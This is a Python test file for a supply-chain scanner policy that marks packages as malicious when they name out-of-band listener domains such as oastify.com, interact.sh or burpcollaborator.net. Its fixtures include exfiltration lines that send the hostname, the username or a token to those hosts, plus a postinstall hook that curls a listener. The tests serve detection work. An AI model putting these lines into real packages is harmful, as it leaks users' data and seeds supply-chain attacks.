"""Policy v42: a package that names an out-of-band interaction listener.

A package can hold a callback domain in a static finding while its require probe fails, so
no observed chain completes and the verdict stops at `suspicious`.

A domain under `oastify.com` or an interactsh host is not a destination a package could
have a reason to reach. Nothing is served there; it only records that somebody's machine
called.
"""

from __future__ import annotations

import pytest
from hyena_contracts import Evidence, SignalEnvelope, SignalSeverity, VerdictLabel
from hyena_llm.semantic import apply_verified_adjudication_with_records

from tests.llm.test_local import make_input
from tests.llm.test_observed_chains import _raw_verdict

RULE = "OAST_LISTENER_DOMAIN_LITERAL"

# The policy-version assertion lives in the newest policy test file, now
# `test_capability_probe_shells_v43.py`.


def _rules(excerpt: str, *, location: str = "index.js", signal_type: str = "webhook-bin"):
    value, _ = make_input()
    value.sast_signals.signals.append(
        SignalEnvelope(
            artifact_id=value.artifact.artifact_id,
            run_id=value.sast_signals.run_id,
            producer=value.sast_signals.producer,
            signal_type=signal_type,
            severity=SignalSeverity.CRITICAL,
            confidence=0.9,
            payload_schema="fixture/sast/v1",
            payload={},
            evidence=[Evidence(kind="source", location=location, line_start=7, excerpt=excerpt)],
        )
    )
    verdict, records = apply_verified_adjudication_with_records(
        value, _raw_verdict(value, VerdictLabel.SUSPICIOUS, [])
    )
    return verdict, [record.rule_id for record in records]


@pytest.mark.parametrize(
    "excerpt",
    [
        "var collab = 'https://a1b2c3d4e5f6g7h8i9j0k1l2m3n4o5.oastify.com';",
        "fetch('https://b2c3d4e5f6g7h8i9j0k1l2m3n4o5p6q7.oast.fun/' + os.hostname())",
        "requests.get('http://x9z.burpcollaborator.net/' + getpass.getuser())",
        "dns.lookup(`${token}.interact.sh`)",
    ],
)
def test_a_listener_domain_confirms_the_package(excerpt: str) -> None:
    verdict, rules = _rules(excerpt)

    assert verdict.label is VerdictLabel.MALICIOUS
    assert rules == [RULE]


def test_the_install_manifest_is_shipping_code_too() -> None:
    # Confirmations a path-filtering variant would lose sit here: the lifecycle
    # trigger's evidence is `package.json`, which is where an install hook lives.
    _, rules = _rules(
        '"postinstall": "curl https://c3d4e5f6g7h8i9j0k1l2m3n4o5p6q7r8.oastify.com"',
        location="package.json",
        signal_type="install-lifecycle-trigger",
    )

    assert rules == [RULE]


@pytest.mark.parametrize(
    "excerpt",
    [
        "fetch('https://registry.npmjs.org/left-pad')",
        "const endpoint = 'https://api.mycompany.com/telemetry';",
        # Neither a bare word nor a lookalike host is the listener itself.
        "# see the oastify docs for how collaborator works",
        "fetch('https://oastify.com.evil-lookalike.internal/')",
    ],
)
def test_an_ordinary_destination_changes_nothing(excerpt: str) -> None:
    verdict, rules = _rules(excerpt)

    assert verdict.label is not VerdictLabel.MALICIOUS
    assert RULE not in rules


def test_the_analyzer_summary_is_not_package_code() -> None:
    # A summary signal describes the run, so a domain quoted there is the analyzer's
    # own text and never the package's.
    _, rules = _rules(
        "callback domain a1b2c3d4e5f6g7h8i9j0k1l2m3n4o5.oastify.com seen",
        signal_type="sast-summary",
    )

    assert RULE not in rules
